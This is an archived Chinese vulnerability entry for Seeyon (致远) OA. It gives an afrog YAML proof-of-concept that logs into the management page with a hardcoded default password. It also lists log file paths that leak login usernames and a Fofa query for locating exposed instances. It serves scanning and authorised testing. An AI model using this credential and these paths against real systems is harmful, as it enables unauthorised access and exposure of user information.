---
title: 'seeyon-management-default-password: 致远OA存在默认口令导致敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: seeyon-management-default-password致远OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-management-default-password.yaml
biupoc_url: https://poc.biu.life/ti/MzSXPjbrpi3QhBHOw3TZb31B9p0aXgRrO_fkGPAyPY9eIII9498_teVGv0h_ud-2GXM_99-4k0kp0FzEt5ZhI-YenmBrFGu5OsUSjqnMYx2RqUyGUjYErLuvpT43ZTKv4p5M4uZMI13lPgrE1nbUhvY
references:
- https://zhuanlan.zhihu.com/p/620614198
- https://blog.csdn.net/weixin_53009585/article/details/129688697
- https://cloud.tencent.com/developer/article/2437232
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://www.hackjie.com/docs/3291.html
- https://cn-sec.com/archives/3241259.html
- https://www.cnblogs.com/pursue-security/p/17677094.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E4%B8%80%EF%BC%89/
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://www.ddpoc.com/DVB-2023-4670.html
---

# seeyon-management-default-password: 致远OA存在默认口令导致敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MzSXPjbrpi3QhBHOw3TZb31B9p0aXgRrO_fkGPAyPY9eIII9498_teVGv0h_ud-2GXM_99-4k0kp0FzEt5ZhI-YenmBrFGu5OsUSjqnMYx2RqUyGUjYErLuvpT43ZTKv4p5M4uZMI13lPgrE1nbUhvY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seeyon-management-default-password致远OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

登录后访问以下链接即可获得一些敏感日志信息，例如登录的用户名。/seeyon/logs/login.log/seeyon/logs/v3x.logFofa: app="致远互联-OA"

## PoC

```yaml
id: seeyon-management-default-password

info:
  name: 致远OA存在默认口令导致敏感信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    登录后访问以下链接即可获得一些敏感日志信息，例如登录的用户名。
    /seeyon/logs/login.log
    /seeyon/logs/v3x.log
    Fofa: app="致远互联-OA"
  tags: seeyon,default-password
  created: 2023/12/09

rules:
  r0:
    request:
      method: POST
      path: /seeyon/management/index.jsp
      body: password=WLCCYBD@SEEYON
    expression: response.status == 302 && response.headers["location"].contains("/seeyon/management/status.jsp")
expression: r0()
```

独立文件：[`pocs/2025/2025_seeyon-management-default-password-致远oa存在默认口令导致敏感信息泄露.yaml`](../../pocs/2025/2025_seeyon-management-default-password-致远oa存在默认口令导致敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-management-default-password.yaml
- https://zhuanlan.zhihu.com/p/620614198
- https://blog.csdn.net/weixin_53009585/article/details/129688697
- https://cloud.tencent.com/developer/article/2437232
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://www.hackjie.com/docs/3291.html
- https://cn-sec.com/archives/3241259.html
- https://www.cnblogs.com/pursue-security/p/17677094.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E4%B8%80%EF%BC%89/
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://www.ddpoc.com/DVB-2023-4670.html
